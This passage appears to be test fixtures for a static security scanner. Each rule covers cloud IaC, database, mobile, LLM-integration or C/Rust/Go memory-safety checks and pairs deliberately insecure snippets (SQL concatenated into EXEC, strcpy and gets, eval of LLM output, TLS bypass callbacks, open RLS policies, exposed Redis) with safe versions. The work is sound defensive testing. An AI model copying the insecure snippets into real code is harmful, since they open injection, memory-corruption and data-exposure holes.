      { label: "Azure publicNetworkAccess: 'Disabled' ignored", file: "infra/sql.bicep", content: `  publicNetworkAccess: 'Disabled'`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-iac-s3-public-access-block-disabled",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "AWS S3 public access block disabled",
    positives: [
      { label: "block_public_acls = false", file: "infra/s3.tf", content: `  block_public_acls = false`, expectedLine: 1 },
    ],
    negatives: [
      { label: "All S3 public access blocks true", file: "infra/s3.tf", content: `  block_public_acls = true\n  block_public_policy = true` },
    ],
    edges: [
      { label: "restrict_public_buckets = false caught", file: "infra/s3.tf", content: `  restrict_public_buckets = false`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-iac-imdsv1-allowed",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "AWS EC2 IMDSv1 allowed (http_tokens = optional)",
    positives: [
      { label: 'http_tokens = "optional"', file: "infra/ec2.tf", content: `  metadata_options {\n    http_tokens = "optional"\n  }`, expectedLine: 2 },
    ],
    negatives: [
      { label: 'IMDSv2 http_tokens = "required"', file: "infra/ec2.tf", content: `  metadata_options {\n    http_tokens = "required"\n  }` },
    ],
    edges: [
      { label: "CloudFormation HttpTokens: optional caught", file: "infra/ec2.yaml", content: `        HttpTokens: "optional"`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-iac-nginx-server-tokens-or-autoindex",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Nginx autoindex on or server_tokens on",
    positives: [
      { label: "autoindex on;", file: "nginx.conf", content: `  location /uploads {\n    autoindex on;\n  }`, expectedLine: 2 },
      { label: "server_tokens on;", file: "nginx.conf", content: `  http {\n    server_tokens on;\n  }`, expectedLine: 2 },
    ],
    negatives: [
      { label: "autoindex off; server_tokens off;", file: "nginx.conf", content: `  location /uploads {\n    autoindex off;\n    server_tokens off;\n  }` },
    ],
    edges: [
      { label: "Commented autoindex on ignored", file: "nginx.conf", content: `  # autoindex on;`, expectHit: false },
    ],
  },

  // ── DOMAIN 13: DATABASE SECURITY (7 rules) ───────────────────────────────
  {
    ruleId: "sec-db-rls-disabled-or-public-grant",
    domain: "database",
    kind: "code",
    vulnerability: "Database RLS disabled or GRANT ALL TO PUBLIC / SUPERUSER",
    positives: [
      { label: "DISABLE ROW LEVEL SECURITY", file: "db/migrations/004.sql", content: `ALTER TABLE invoices DISABLE ROW LEVEL SECURITY;`, expectedLine: 1 },
    ],
    negatives: [
      { label: "ENABLE ROW LEVEL SECURITY", file: "db/migrations/004.sql", content: `ALTER TABLE invoices ENABLE ROW LEVEL SECURITY;` },
    ],
    edges: [
      { label: "GRANT ALL PRIVILEGES TO PUBLIC caught", file: "db/migrations/004.sql", content: `GRANT ALL PRIVILEGES ON TABLE users TO PUBLIC;`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-db-sql-dynamic-exec",
    domain: "database",
    kind: "code",
    vulnerability: "SQL injection in PL/pgSQL EXECUTE or T-SQL EXEC",
    positives: [
      { label: "PL/pgSQL EXECUTE concat", file: "db/funcs.sql", content: `EXECUTE 'SELECT * FROM users WHERE name = ' || p_name;`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Safe EXECUTE format(%I, %L)", file: "db/funcs.sql", content: `EXECUTE format('SELECT * FROM %I WHERE name = %L', p_tbl, p_name);` },
    ],
    edges: [
      { label: "T-SQL EXEC concat caught", file: "db/procs.sql", content: `EXEC('DELETE FROM orders WHERE id = ' + @orderId);`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-db-security-definer-search-path",
    domain: "database",
    kind: "code",
    vulnerability: "PostgreSQL SECURITY DEFINER missing SET search_path",
    positives: [
      { label: "SECURITY DEFINER without search_path", file: "db/fn.sql", content: `CREATE FUNCTION get_secret() RETURNS text\nLANGUAGE plpgsql SECURITY DEFINER AS $$ BEGIN RETURN 'x'; END; $$;`, expectedLine: 2 },
    ],
    negatives: [
      { label: "SECURITY DEFINER with SET search_path", file: "db/fn.sql", content: `CREATE FUNCTION get_secret() RETURNS text\nLANGUAGE plpgsql SECURITY DEFINER\nSET search_path = pg_catalog, pg_temp\nAS $$ BEGIN RETURN 'x'; END; $$;` },
    ],
    edges: [
      { label: "SECURITY INVOKER ignored", file: "db/fn.sql", content: `LANGUAGE plpgsql SECURITY INVOKER AS $$ BEGIN END; $$;`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-db-sslmode-disable",
    domain: "database",
    kind: "code",
    vulnerability: "Database TLS explicitly disabled (sslmode=disable)",
    positives: [
      { label: "Remote DB with sslmode=disable", file: "src/db.ts", content: `const url = "postgres://prod-db.internal:5432/app?sslmode=disable";`, expectedLine: 1 },
    ],
    negatives: [
      { label: "sslmode=verify-full", file: "src/db.ts", content: `const url = "postgres://prod-db.internal:5432/app?sslmode=verify-full";` },
    ],
    edges: [
      { label: "Localhost sslmode=disable skipped", file: "src/db.ts", content: `const url = "postgres://localhost:5432/dev?sslmode=disable";`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-db-rls-permissive-always-true",
    domain: "database",
    kind: "code",
    vulnerability: "Permissive RLS write policy USING (true) / WITH CHECK (true)",
    positives: [
      { label: "CREATE POLICY FOR ALL USING (true)", file: "db/rls.sql", content: `CREATE POLICY open_all ON orders FOR ALL\n  USING (true);`, expectedLine: 2 },
    ],
    negatives: [
      { label: "Tenant-scoped RLS policy", file: "db/rls.sql", content: `CREATE POLICY tenant_iso ON orders FOR ALL\n  USING (tenant_id = current_setting('app.tenant_id')::uuid);` },
    ],
    edges: [
      { label: "Read-only public catalog FOR SELECT USING (true) skipped", file: "db/rls.sql", content: `CREATE POLICY pub_read ON catalog FOR SELECT\n  USING (true);`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-db-mysql-local-infile",
    domain: "database",
    kind: "code",
    vulnerability: "MySQL allowLoadLocalInfile / local_infile enabled",
    positives: [
      { label: "allowLoadLocalInfile=true", file: "config/db.properties", content: `jdbc.url=jdbc:mysql://db.internal/app?allowLoadLocalInfile=true`, expectedLine: 1 },
    ],
    negatives: [
      { label: "allowLoadLocalInfile=false", file: "config/db.properties", content: `jdbc.url=jdbc:mysql://db.internal/app?allowLoadLocalInfile=false` },
    ],
    edges: [
      { label: "my.cnf local_infile=1 caught", file: "config/my.cnf", content: `local_infile=1`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-db-redis-no-auth-public-bind",
    domain: "database",
    kind: "code",
    vulnerability: "Redis protected-mode no or unauthenticated bind 0.0.0.0",
    positives: [
      { label: "protected-mode no", file: "redis.conf", content: `protected-mode no`, expectedLine: 1 },
      { label: "bind 0.0.0.0 without requirepass", file: "redis.conf", content: `bind 0.0.0.0\nport 6379`, expectedLine: 1 },
    ],
    negatives: [
      { label: "protected-mode yes + loopback bind", file: "redis.conf", content: `bind 127.0.0.1 ::1\nprotected-mode yes` },
      { label: "bind 0.0.0.0 protected by requirepass", file: "redis.conf", content: `bind 0.0.0.0\nrequirepass strong_vault_injected_pass` },
    ],
    edges: [
      { label: "Commented protected-mode no ignored", file: "redis.conf", content: `# protected-mode no`, expectHit: false },
    ],
  },

  // ── DOMAIN 14: MOBILE SECURITY (7 + 2 legacy = 9 rules) ──────────────────
  {
    ruleId: "sec-mobile-ios-ats-bypass",
    domain: "mobile",
    kind: "code",
    vulnerability: "iOS Info.plist NSAllowsArbitraryLoads = true",
    positives: [
      { label: "NSAllowsArbitraryLoads true", file: "ios/App/Info.plist", content: `<key>NSAllowsArbitraryLoads</key>\n<true/>`, expectedLine: 1 },
    ],
    negatives: [
      { label: "NSAllowsArbitraryLoads false", file: "ios/App/Info.plist", content: `<key>NSAllowsArbitraryLoads</key>\n<false/>` },
    ],
    edges: [
      { label: "Unrelated plist key ignored", file: "ios/App/Info.plist", content: `<key>UIRequiresFullScreen</key>\n<true/>`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-mobile-android-webview-unsafe",
    domain: "mobile",
    kind: "code",
    vulnerability: "Android WebView SSL bypass / universal file access / JS bridge",
    positives: [
      { label: "onReceivedSslError handler.proceed()", file: "app/src/main/kotlin/WebView.kt", content: `override fun onReceivedSslError(v: WebView, handler: SslErrorHandler, e: SslError) { handler.proceed() }`, expectedLine: 1 },
    ],
    negatives: [
      { label: "handler.cancel() on SSL error", file: "app/src/main/kotlin/WebView.kt", content: `override fun onReceivedSslError(v: WebView, handler: SslErrorHandler, e: SslError) { handler.cancel() }` },
    ],
    edges: [
      { label: "allowUniversalAccessFromFileURLs = true caught", file: "app/src/main/kotlin/WebView.kt", content: `webView.settings.allowUniversalAccessFromFileURLs = true`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-mobile-plaintext-secret-storage",
    domain: "mobile",
    kind: "code",
    vulnerability: "Sensitive token saved in plaintext mobile storage",
    positives: [
      { label: "AsyncStorage.setItem auth_token", file: "src/mobileAuth.ts", content: `await AsyncStorage.setItem("auth_token", jwt);`, expectedLine: 1 },
    ],
    negatives: [
      { label: "EncryptedSharedPreferences skipped", file: "app/src/main/kotlin/Auth.kt", content: `val prefs = EncryptedSharedPreferences.create(ctx, "sec", masterKey)\nprefs.edit().putString("access_token", tok)` },
    ],
    edges: [
      { label: "UserDefaults.standard.set password caught", file: "App/Auth.swift", content: `UserDefaults.standard.set(pwd, forKey: "user_password")`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-mobile-android-mutable-pending-intent",
    domain: "mobile",
    kind: "code",
    vulnerability: "Android PendingIntent FLAG_MUTABLE or missing FLAG_IMMUTABLE",
    positives: [
      { label: "PendingIntent.FLAG_MUTABLE", file: "app/src/main/kotlin/Notify.kt", content: `PendingIntent.getActivity(ctx, 0, intent, PendingIntent.FLAG_MUTABLE)`, expectedLine: 1 },
    ],
    negatives: [
      { label: "PendingIntent.FLAG_IMMUTABLE", file: "app/src/main/kotlin/Notify.kt", content: `PendingIntent.getActivity(ctx, 0, intent, PendingIntent.FLAG_IMMUTABLE)` },
    ],
    edges: [
      { label: "PendingIntent.getBroadcast missing FLAG_IMMUTABLE caught", file: "app/src/main/kotlin/Notify.kt", content: `PendingIntent.getBroadcast(ctx, 0, intent, PendingIntent.FLAG_UPDATE_CURRENT)`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-mobile-android-manifest-debug-backup",
    domain: "mobile",
    kind: "code",
    vulnerability: "AndroidManifest android:debuggable='true' / allowBackup='true'",
    positives: [
      { label: 'android:debuggable="true"', file: "android/app/src/main/AndroidManifest.xml", content: `<application android:debuggable="true">`, expectedLine: 1 },
    ],
    negatives: [
      { label: 'android:allowBackup="false"', file: "android/app/src/main/AndroidManifest.xml", content: `<application android:allowBackup="false">` },
    ],
    edges: [
      { label: 'android:allowBackup="true" caught', file: "android/app/src/main/AndroidManifest.xml", content: `<application android:allowBackup="true">`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-mobile-android-exported-component",
    domain: "mobile",
    kind: "code",
    vulnerability: "Exported Android non-launcher activity/service/receiver/provider missing android:permission",
    positives: [
      { label: "Exported service without permission", file: "android/app/src/main/AndroidManifest.xml", content: `<service android:name=".SyncService"\n  android:exported="true" />`, expectedLine: 2 },
      { label: "Exported non-launcher activity without permission", file: "android/app/src/main/AndroidManifest.xml", content: `<activity android:name=".DeepLinkInternalActivity"\n  android:exported="true" />`, expectedLine: 2 },
    ],
    negatives: [
      { label: "Exported service guarded by android:permission", file: "android/app/src/main/AndroidManifest.xml", content: `<service android:name=".SyncService"\n  android:exported="true"\n  android:permission="com.app.PERM_SYNC" />` },
      { label: "Exported MAIN/LAUNCHER activity allowed", file: "android/app/src/main/AndroidManifest.xml", content: `<activity android:name=".MainActivity" android:exported="true">\n  <intent-filter>\n    <action android:name="android.intent.action.MAIN" />\n    <category android:name="android.intent.category.LAUNCHER" />\n  </intent-filter>\n</activity>` },
    ],
    edges: [
      { label: "Unexported receiver safe", file: "android/app/src/main/AndroidManifest.xml", content: `<receiver android:name=".LocalReceiver" android:exported="false" />`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-mobile-ios-weak-keychain-accessibility",
    domain: "mobile",
    kind: "code",
    vulnerability: "iOS Keychain kSecAttrAccessibleAlways*",
    positives: [
      { label: "kSecAttrAccessibleAlways", file: "App/Keychain.swift", content: `query[kSecAttrAccessible as String] = kSecAttrAccessibleAlways`, expectedLine: 1 },
    ],
    negatives: [
      { label: "kSecAttrAccessibleWhenUnlockedThisDeviceOnly", file: "App/Keychain.swift", content: `query[kSecAttrAccessible as String] = kSecAttrAccessibleWhenUnlockedThisDeviceOnly` },
    ],
    edges: [
      { label: "kSecAttrAccessibleAlwaysThisDeviceOnly caught", file: "App/Keychain.swift", content: `let acc = kSecAttrAccessibleAlwaysThisDeviceOnly`, expectHit: true },
    ],
  },
  {
    ruleId: "dart-tls-bypass",
    domain: "mobile",
    kind: "legacy-mobile",
    vulnerability: "Flutter/Dart badCertificateCallback => true TLS bypass",
    positives: [
      { label: "badCertificateCallback returning true", file: "lib/net/client.dart", content: `client.badCertificateCallback = (cert, host, port) => true;`, expectedLine: 1 },
    ],
    negatives: [
      { label: "badCertificateCallback returning false", file: "lib/net/client.dart", content: `client.badCertificateCallback = (cert, host, port) => false;` },
    ],
    edges: [
      { label: "Dart unit test file exempt", file: "test/net/client_test.dart", content: `client.badCertificateCallback = (cert, host, port) => true;`, expectHit: false },
    ],
  },
  {
    ruleId: "android-cleartext-traffic",
    domain: "mobile",
    kind: "legacy-mobile",
    vulnerability: "AndroidManifest android:usesCleartextTraffic='true'",
    positives: [
      { label: "Release AndroidManifest cleartext true", file: "android/app/src/main/AndroidManifest.xml", content: `<application android:usesCleartextTraffic="true">`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Release AndroidManifest cleartext false", file: "android/app/src/main/AndroidManifest.xml", content: `<application android:usesCleartextTraffic="false">` },
    ],
    edges: [
      { label: "Debug variant AndroidManifest exempt", file: "android/app/src/debug/AndroidManifest.xml", content: `<application android:usesCleartextTraffic="true">`, expectHit: false },
    ],
  },

  // ── DOMAIN 15: AI / LLM SECURITY (6 rules) ───────────────────────────────
  {
    ruleId: "sec-llm-unsafe-output-execution",
    domain: "ai-llm",
    kind: "code",
    vulnerability: "LLM output passed directly to eval/exec/shell/HTML sink",
    positives: [
      { label: "eval(llmResponse)", file: "src/agent.ts", content: `const val = eval(llmResponse);`, expectedLine: 1 },
    ],
    negatives: [
      { label: "JSON.parse(llmResponse) with schema", file: "src/agent.ts", content: `const val = OutputSchema.parse(JSON.parse(llmResponse));` },
    ],
    edges: [
      { label: "innerHTML = aiResponse caught", file: "src/chat.ts", content: `panel.innerHTML = aiResponse;`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-llm-system-prompt-injection",
    domain: "ai-llm",
    kind: "code",
    vulnerability: "User input interpolated directly into LLM system prompt",
    positives: [
      { label: "req.body interpolated in system role", file: "src/chat.ts", content: "const msg = { role: 'system', content: `You are helpful. Context: ${req.body.notes}` };", expectedLine: 1 },
    ],
    negatives: [
      { label: "Static system prompt + separate user message", file: "src/chat.ts", content: `const msg = { role: "system", content: "You are a read-only assistant." };` },
    ],
    edges: [
      { label: "Python systemPrompt f-string caught", file: "app/chat.py", content: `systemPrompt = f"Rules for {request.json['user']}"`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-llm-sql-output-execution",
    domain: "ai-llm",
    kind: "code",
    vulnerability: "LLM-generated SQL executed directly against DB",
    positives: [
      { label: "db.query(llmSql)", file: "src/analytics.ts", content: `const rows = await db.query(llmSql);`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Parameterized pre-approved query", file: "src/analytics.ts", content: `const rows = await db.query("SELECT count(*) FROM events WHERE tenant_id = $1", [tenantId]);` },
    ],
    edges: [
      { label: "cursor.execute(generatedSql) caught", file: "app/analytics.py", content: `cursor.execute(generatedSql)`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-llm-excessive-agency-unrestricted-tool",
    domain: "ai-llm",
    kind: "code",
    vulnerability: "LLM agent granted unrestricted Shell/Python REPL tool",
    positives: [
      { label: "allow_dangerous_code=True", file: "app/agent.py", content: `agent = create_pandas_dataframe_agent(llm, df, allow_dangerous_code=True)`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Read-only structured calculator tool", file: "app/agent.py", content: `tools = [ReadOnlySearchTool()]` },
    ],
    edges: [
      { label: "ShellTool() caught", file: "app/agent.py", content: `tools = [ShellTool()]`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-llm-system-prompt-secret-leak",
    domain: "ai-llm",
    kind: "code",
    vulnerability: "Secret / API key / DB URL embedded in LLM prompt",
    positives: [
      { label: "DATABASE_URL in systemPrompt", file: "src/ai.ts", content: "const systemPrompt = `DB: ${process.env.DATABASE_URL}`;", expectedLine: 1 },
    ],
    negatives: [
      { label: "Prompt without secret env vars", file: "src/ai.ts", content: "const systemPrompt = `Locale: ${userLocale}`;" },
    ],
    edges: [
      { label: "Python os.environ API_KEY in prompt caught", file: "app/ai.py", content: `prompt = f"Key={os.environ['ADMIN_API_KEY']}"`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-llm-rag-unscoped-vector-query",
    domain: "ai-llm",
    kind: "code",
    vulnerability: "RAG vector search missing tenant/ACL filter",
    positives: [
      { label: "similarity_search without filter", file: "app/rag.py", content: `docs = vectorstore.similarity_search(query, k=5)`, expectedLine: 1 },
    ],
    negatives: [
      { label: "similarity_search with tenant filter", file: "app/rag.py", content: `docs = vectorstore.similarity_search(query, k=5, filter={"tenant_id": tenant_id})` },
    ],
    edges: [
      { label: "TS similaritySearch without filter caught", file: "src/rag.ts", content: `const docs = await store.similaritySearch(query, 4);`, expectHit: true },
    ],
  },

  // ── DOMAIN 16: MEMORY SAFETY & SYSTEM SECURITY (8 rules) ─────────────────
  {
    ruleId: "sec-mem-c-unbounded-string-copy",
    domain: "memory-system",
    kind: "code",
    vulnerability: "C/C++ unbounded buffer copy (gets/strcpy/strcat/sprintf)",
    positives: [
      { label: "strcpy into fixed buffer", file: "src/parser.c", content: `strcpy(dest, user_input);`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Bounded snprintf", file: "src/parser.c", content: `snprintf(dest, sizeof(dest), "%s", user_input);` },
    ],
    edges: [
      { label: "gets(buf) caught", file: "src/parser.c", content: `gets(buf);`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-mem-c-format-string",
    domain: "memory-system",
    kind: "code",
    vulnerability: "C/C++ non-literal format string (printf(var))",
    positives: [
      { label: "printf(user_msg)", file: "src/log.c", content: `printf(user_msg);`, expectedLine: 1 },
    ],
    negatives: [
      { label: 'Constant format printf("%s", user_msg)', file: "src/log.c", content: `printf("%s", user_msg);` },
    ],
    edges: [
      { label: "syslog(LOG_INFO, msg) caught", file: "src/log.c", content: `syslog(LOG_INFO, msg);`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-mem-c-scanf-unbounded",
    domain: "memory-system",
    kind: "code",
    vulnerability: "C/C++ unbounded %s in scanf/sscanf/fscanf",
    positives: [
      { label: 'sscanf(line, "%s", buf)', file: "src/input.c", content: `sscanf(line, "%s", buf);`, expectedLine: 1 },
    ],
    negatives: [
      { label: 'Width-bounded sscanf "%63s"', file: "src/input.c", content: `sscanf(line, "%63s", buf);` },
    ],
    edges: [
      { label: 'scanf("%s", name) caught', file: "src/input.cpp", content: `scanf("%s", name);`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-mem-c-command-system-popen",
    domain: "memory-system",
    kind: "code",
    vulnerability: "C/C++ OS command injection via system() / popen()",
    positives: [
      { label: "system(cmd_buf)", file: "src/exec.c", content: `system(cmd_buf);`, expectedLine: 1 },
    ],
    negatives: [
      { label: 'Constant literal system("clear")', file: "src/exec.c", content: `system("clear");` },
    ],
    edges: [
      { label: "popen(user_cmd, 'r') caught", file: "src/exec.cpp", content: `FILE *fp = popen(user_cmd, "r");`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-mem-c-integer-overflow-alloc",
    domain: "memory-system",
    kind: "code",
    vulnerability: "C/C++ unchecked integer overflow in malloc(n * sizeof(...))",
    positives: [
      { label: "malloc(count * sizeof(Item))", file: "src/buf.c", content: `Item *arr = malloc(count * sizeof(Item));`, expectedLine: 1 },
    ],
    negatives: [
      { label: "calloc(count, sizeof(Item))", file: "src/buf.c", content: `Item *arr = calloc(count, sizeof(Item));` },
    ],
    edges: [
      { label: "SIZE_MAX guard before malloc skipped", file: "src/buf.c", content: `if (count > SIZE_MAX / sizeof(Item)) return NULL;\nItem *arr = malloc(count * sizeof(Item));`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-mem-c-use-after-free-free-not-nulled",
    domain: "memory-system",
    kind: "code",
    vulnerability: "C/C++ Use-After-Free / Double-Free after free(ptr)",
    positives: [
      { label: "Dereference after free(node)", file: "src/list.c", content: `free(node);\nint v = node->value;`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Pointer nulled after free", file: "src/list.c", content: `free(node);\nnode = NULL;` },
      { label: "Early return after free(buf) inside error branch (FP regression)", file: "src/mem.c", content: `if (err) { free(buf); return -1; }\nint x = buf->len;` },
    ],
    edges: [
      { label: "Double free(buf) caught", file: "src/list.c", content: `free(buf);\nfree(buf);`, expectHit: true },
      { label: "Multi-line error block closing before use ignored", file: "src/mem.c", content: `if (err) {\n  free(buf);\n  goto cleanup;\n}\nint x = buf->len;`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-mem-rust-unsafe-raw-ptr",
    domain: "memory-system",
    kind: "code",
    vulnerability: "Rust unsafe transmute / from_raw_parts without // SAFETY:",
    positives: [
      { label: "mem::transmute without SAFETY comment", file: "src/ffi.rs", content: `let x: u64 = unsafe { std::mem::transmute(bytes) };`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Safe u64::from_le_bytes", file: "src/ffi.rs", content: `let x: u64 = u64::from_le_bytes(bytes);` },
    ],
    edges: [
      { label: "Documented // SAFETY: invariant skipped", file: "src/ffi.rs", content: `// SAFETY: ptr is non-null, aligned, and valid for len bytes\nlet s = unsafe { std::slice::from_raw_parts(ptr, len) };`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-mem-go-unsafe-pointer",
    domain: "memory-system",
    kind: "code",
    vulnerability: "Go unsafe.Pointer(uintptr(...)) / reflect.SliceHeader",
    positives: [
      { label: "reflect.SliceHeader cast", file: "internal/mem.go", content: `hdr := (*reflect.SliceHeader)(unsafe.Pointer(&b))`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Safe copy into byte slice", file: "internal/mem.go", content: `dst := append([]byte(nil), src...)` },
    ],
    edges: [
      { label: "unsafe.Pointer(uintptr(addr)) caught", file: "internal/mem.go", content: `p := unsafe.Pointer(uintptr(base) + offset)`, expectHit: true },
    ],
  },
];
